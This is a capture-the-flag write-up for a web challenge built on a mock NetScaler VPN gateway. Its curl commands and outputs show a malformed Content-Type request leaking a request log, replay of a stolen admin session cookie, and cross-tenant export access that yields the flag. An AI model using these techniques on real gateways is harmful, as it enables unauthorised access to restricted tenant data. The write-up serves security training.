# Gateway

Web, hard, 500 pts.

Flag: `rectf26{13af6d4e7b6b7f187673bb2a35abf4d0}`

This was a VPN gateway appliance, a Python mock of NetScaler Gateway 14.1. The description said it answers a malformed login with more than it should and it has tenants so I knew the bug was in the error path and not in the login logic.

Every login I sent came back the same, 65 bytes of `Initialized=1` with a fresh random `NSC_AAA` cookie:

```bash
curl -s -X POST http://chall.ctf.onl:33770/p/u/doAuthentication.do \
  --data 'login=admin&passwd=definitelywrong'
```

```text
Initialized=1
NSC_AAA=79ecdfd6b8cc3721effd0072a2c94522; path=/
```

Good login or bad login looked identical from the response so guessing credentials was dead. I threw the usual stuff at it like SQLi and command injection and header injection and path and query tricks and a SAML bypass on `/cgi/samlauth` that just 404'd and every tenant format I could think of in the login string. None of it did anything and I got the same 65 bytes back every time.

The one request that behaved differently was a JSON body sent with a form Content-Type. The parser wants `a=b&c=d` and I gave it `{...}` so it fell into a different handler:

```bash
curl -s -X POST http://chall.ctf.onl:33770/p/u/doAuthentication.do \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '{"login":"admin","passwd":{"$ne":""}}'
```

```text
Initialized=0
... user=guest; NSC_AAA=c2f9a8b1228824595323cbf0e04628f8; user=guest; POST /p/u/doAuthentication.do; NSC_AAA=221e0b50664012c389a6f6717ef2b75b; POST /p/u/doAuthentication.do; NSC_AAA=221e0b50664012c389a6f6717ef2b75b;
```

`Initialized=0` instead of `1` and the body is a tail of the server's own request log. Every cookie I generated showed up as `NSC_AAA=<random>; user=guest;` but one cookie, `221e0b50664012c389a6f6717ef2b75b`, kept appearing with no `user=guest` after it. That is the tell since a failed login resolves to guest and a logged-in session doesn't. It also stayed put across every dump I pulled while all my own cookies rotated so it was a pre-seeded admin session sitting in the log.

The cookie only works on `/admin/*`. Replaying it on `/admin/tenants` listed three tenants:

```bash
curl -s -H "Cookie: NSC_AAA=221e0b50664012c389a6f6717ef2b75b" \
  http://chall.ctf.onl:33770/admin/tenants
```

```text
1  ops-internal               gold        /admin/export?tenant=1
2  field-services             silver      /admin/export?tenant=2
3  acquisition-due-diligence  restricted  /admin/export?tenant=3
```

The session's scope was tenant 1 but the export endpoint accepted the cookie for all three so I exported the restricted one:

```bash
curl -s -H "Cookie: NSC_AAA=221e0b50664012c389a6f6717ef2b75b" \
  "http://chall.ctf.onl:33770/admin/export?tenant=3"
```

```text
rectf26{13af6d4e7b6b7f187673bb2a35abf4d0}
```

## Notes

The whole thing turned on one request with a deliberately wrong Content-Type. Malformed input isn't always injection, here it just tripped a diagnostic handler that dumped the request log and once I could read the log I only had to spot the one cookie that wasn't a guest. The log is a sliding window of about 300 chars so the admin cookie can get pushed out by your own requests. I got lucky it was still there when I read it, the fix otherwise is to dump right after one probe with nothing in between.
